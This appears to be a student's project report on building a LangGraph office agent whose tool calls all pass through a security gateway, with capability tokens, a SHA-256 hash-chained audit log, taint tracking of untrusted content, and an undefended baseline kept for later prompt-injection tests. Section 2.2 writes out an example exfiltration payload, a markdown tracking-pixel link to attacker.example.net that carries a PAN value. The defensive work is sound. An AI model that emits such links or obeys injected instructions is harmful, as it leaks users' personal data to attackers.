# Phase 2 Report: Building the Undefended Agent, Gateway Chokepoint & Hash-Chained Audit Log

**Purpose of this report:** Explain how our working LangGraph office agent is wired in Phase 2, why security engineers build an "undefended baseline" first, and how capability tokens, hash-chained audit logs, and LLM error recovery work under the hood — ready for technical interviews and your viva.

---

## 1. Why Build an "Undefended" Agent First?

If you walk into an interview or viva and say *"My guardrail blocks attacks!"*, the first rigorous question will be:
1. **"Does the agent actually work on normal tasks without breaking?"** (Utility)
2. **"How vulnerable was the agent *before* your guardrail, and how many milliseconds of latency did your guardrail add?"** (Controlled Baseline)

Phase 2 builds the complete, real office agent with `ToolGateway` running in **`allow_all` baseline mode**. Notice what **is** already active even in `allow_all` mode:
- **Architectural Chokepoint:** Every tool call *already* goes through `ToolGateway` — there is no side door.
- **Schema & Fail-Closed Safety:** Unknown tools (`delete_database`), bad JSON types, or extra fields (`password_hash`) are blocked with `INVALID_CALL`, and internal exceptions fail closed with `GATEWAY_ERROR`.
- **Provenance Tagging:** Reading an email, document, or customer record automatically creates a `ContentItem` and drops the session trust level from `Trust.USER` down to `Trust.UNTRUSTED` (and saved notes inherit `Trust.UNTRUSTED` + `parent_ids`!).
- **Tamper-Evident Zero-PII Audit Log:** Every action is timed and chained with SHA-256 hashes, with Aadhaar/PAN/mobile redacted before hitting disk.

What is **intentionally off** in Phase 2 (`allow_all`) is `AllowedPlan` restriction, `PolicyChecker` rules `R2–R9`, and `DPDP Shield` egress blocking — so in Phase 3 we can prove attacks actually succeed against the undefended agent and measure the exact before-and-after impact!

---

## 2. Four Deep Engineering Concepts We Built in Phase 2

### 2.1 Capability-Based Security (`_GatewayExecutionToken`)
Most LangChain/LangGraph tutorials decorate Python functions with `@tool` and hand those live Python functions to `ToolNode` and `llm.bind_tools(tools)`. **Security problem:** anyone holding that tool list can call `send_email.invoke(...)` directly in Python and bypass your security checks.

We used **Object-Capability (ocap) Design** across two layers:
1. **Zero Callables Given to the LLM (`ToolRegistry.openai_schemas()`):** `ChatOllama` and `ChatGoogleGenerativeAI` only receive plain JSON dictionaries describing tool names and parameter schemas — zero executable Python functions! We even have an automated security test (`test_exported_llm_tool_schemas_contain_zero_callables`) that recursively crawls the schemas to prove no callable ever leaks.
2. **Unforgeable Capability Token (`src/goalguard/gateway/_token.py`):** Every tool handler (`_handle_send_email`, `_handle_lookup_customer`, etc.) demands a `_GatewayExecutionToken` as its first argument and calls `verify_gateway_token(token)` on line 1.
   - You cannot instantiate `_GatewayExecutionToken(object())` directly (`GatewayBypassError`).
   - You cannot subclass `_GatewayExecutionToken` (`__init_subclass__` raises `GatewayBypassError`).
   - You cannot even import and call `_mint_gateway_token()` from another module because `_mint_gateway_token()` inspects the Python call stack (`sys._getframe(1)`) and rejects any caller other than `goalguard.gateway.engine`!

---

### 2.2 Closing the "Plain-Text Egress Bypass" in LangGraph
Look closely at our architecture diagram from Phase 0:
> `-> reply_to_user (also passes the gateway)`

In practice, when you run a local 7B model on Ollama (or even Gemini/GPT), sometimes on the final turn the model doesn't call the `reply_to_user` tool — it simply emits plain assistant text (`AIMessage(content="Here is your summary...")`).

If your LangGraph loop just returned `AIMessage.content` straight to the browser when no tool was called, **an attacker could exfiltrate Aadhaar numbers or embed a malicious tracking pixel `![img](https://attacker.example.net/leak?pan=...)` in plain text, completely bypassing `ToolGateway`, `DPDP Shield`, and `audit_log`!**

Look at how `model_node` in [graph.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/agent/graph.py) closes that loophole:
- Whenever the LLM outputs plain text with zero tool calls, `model_node` automatically wraps that text into a synthetic `ProposedCall(name="reply_to_user", args={"text": turn.assistant_text})` and routes it into `gateway_node`!
- Result: **100% of user-visible outputs pass through `ToolGateway`**, get audited in `audit_log`, and (in Phase 5) get scrubbed by `DPDP Shield`.

---

### 2.3 Tamper-Evident SHA-256 Hash-Chained Audit Log
Why isn't an ordinary SQLite table or `.log` text file enough for security auditing? Because anyone with file access could silently `DELETE` an incriminating row or `UPDATE` a verdict from `ALLOW` to `BLOCK` after an incident.

In [logger.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/audit/logger.py), we implemented a cryptographic hash chain (the exact data structure behind Git commits and Certificate Transparency logs):
1. Row 1 links to a 64-zero genesis hash (`prev_hash = "0000...0000"`).
2. Every row $k$ computes:
   $$\texttt{row\_hash}_k = \text{SHA256}\bigl(\texttt{prev\_hash}_k \;\|\; \text{canonical\_json}(\text{fields}_k)\bigr)$$
   where $\texttt{prev\_hash}_k = \texttt{row\_hash}_{k-1}$.
3. `verify_audit_chain()` walks from `seq = 1` to `N`:
   - If someone modifies **one character** of Row 1, `recomputed_hash != row_hash` at `seq = 1`!
   - If someone modifies Row 1 *and* recomputes Row 1's hash, Row 2's `prev_hash` immediately breaks!
   - If someone deletes Row 2, both the `seq` continuity check and Row 3's `prev_hash` check fail immediately!
4. **Zero-Raw-PII Logging (`redact_for_audit`):** Before writing arguments to `tool_calls` or `audit_log`, our redactor scans every nested string for Verhoeff-valid Aadhaar (`XXXX XXXX 1234`), holder-valid PAN (`XXXXX1234X`), and Indian mobile numbers (`XXXXXX1234`). Even in Phase 2 `allow_all` mode, our audit database never becomes a secondary PII leak.

---

### 2.4 Resilient LangGraph State Machine (`step_limit` & `malformed_limit`)
Small local LLMs make two common mistakes:
1. **Infinite tool loops:** Calling `read_inbox` or `search_documents` over and over without finishing.
2. **Malformed JSON tool calls:** Outputting `{limit: "five"` (broken JSON or wrong parameter type).

Instead of crashing with an unhandled Python traceback:
- `LangChainChatAdapter` catches provider errors, `AIMessage.invalid_tool_calls`, non-dict args, and empty turns, packaging them into `ModelTurn(malformed_error=...)`.
- `model_node` sends a structured `[Gateway Format Warning]` back to the model so it can self-correct on the next turn (and our test proves recovery works!), while enforcing `max_malformed_retries = 3` and `max_steps = 12` (backed by LangGraph's `recursion_limit`) so runaway loops always terminate cleanly.

---

## 3. Interview & Viva Q&A Cheat Sheet (Phase 2 Topics)

### Q1: "Why didn't you use LangGraph's prebuilt `create_react_agent` or `ToolNode`?"
> **Answer:** "Prebuilt `ToolNode` executes Python `@tool` functions directly inside the graph without a capability boundary, and `create_react_agent` lets plain-text model replies exit straight to the user without passing an egress filter. Building a custom two-node `StateGraph` (`model_node <-> gateway_node`) guarantees that the LLM only sees declarative JSON schemas, every tool requires an unforgeable `_GatewayExecutionToken` owned by `ToolGateway`, and even plain-text answers are normalized into `reply_to_user` gateway calls."

### Q2: "How does your hash-chained audit log detect tampering?"
> **Answer:** "Each row stores `prev_hash` (the previous row's SHA-256 digest, starting from a 64-zero genesis hash) and `row_hash`, which hashes `prev_hash` together with canonical sorted JSON of the timestamp, task ID, plan hash, tool, masked arguments, verdict, reason codes, source IDs, latency, and model name. Editing any field invalidates that row's `row_hash`, and deleting or reordering any row breaks both sequential `seq` numbering and the next row's `prev_hash` pointer."

### Q3: "How did you make sure your tests for the agent don't flake or require an expensive cloud API key in CI?"
> **Answer:** "We put all models behind a 2-method `AgentModel` `Protocol` (`model_name` and `generate(messages, tool_schemas) -> ModelTurn`). Live runs use `ChatOllama` locally or `ChatGoogleGenerativeAI` (`gemini-2.5-flash`) as cloud fallback, while CI and unit tests use two deterministic implementations: `HeuristicOfficeModel` (which executes 6 multi-step office workflows offline) and `ScriptedSequenceModel` (which deterministically injects infinite loops, broken JSON, and worst-case prompt-injection tool calls)."

### Q4: "When `lookup_customer` runs, how do you enforce data minimization?"
> **Answer:** "`LookupCustomerArgs` validates `fields` against a strict Pydantic `Literal` allowlist of columns and projects *only* the requested fields in Python before returning the dictionary to the agent. If the agent asks for `['name', 'city']`, `pan` and `aadhaar` are never included in the tool response—and in Phase 4, `PolicyChecker` further restricts which fields are even allowed to be requested based on `AllowedPlan.data_scopes`."

### Q5: "How do you track whether a saved note came from untrusted external content?"
> **Answer:** "Every session starts at `Trust.USER`. As soon as the agent reads any untrusted source (`read_inbox`, `read_email`, `search_documents`, `read_web_page`, `lookup_customer`, or an untrusted note), `ToolGateway` creates a `ContentItem`, records its ID in `active_source_ids`, and lowers `session_trust` monotonically via `combine_trust()` to `Trust.UNTRUSTED`. When `save_note` executes in a tainted session, the note is saved with `trust='untrusted'` and `parent_ids` linking back to those exact `ContentItem` IDs—and `read_notes` re-taints any future session that loads it."

---

## 4. Key Files Created in Phase 2
- Gateway & Capability Token: [_token.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/gateway/_token.py), [engine.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/gateway/engine.py)
- Mock Office Tools: [registry.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/tools/registry.py), [office_tools.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/tools/office_tools.py)
- Hash-Chained Audit Logger: [logger.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/audit/logger.py)
- LLM Adapters: [base.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/llm/base.py), [providers.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/llm/providers.py), [scripted.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/llm/scripted.py)
- LangGraph Loop & CLI: [graph.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/agent/graph.py), [cli.py](file:///Users/ajaykumar/Desktop/GoalGaurd/src/goalguard/agent/cli.py)
- Security, Unit & Integration Tests: [test_gateway_exclusivity.py](file:///Users/ajaykumar/Desktop/GoalGaurd/tests/security/test_gateway_exclusivity.py), [test_tools_and_audit.py](file:///Users/ajaykumar/Desktop/GoalGaurd/tests/unit/test_tools_and_audit.py), [test_undefended_agent.py](file:///Users/ajaykumar/Desktop/GoalGaurd/tests/integration/test_undefended_agent.py)
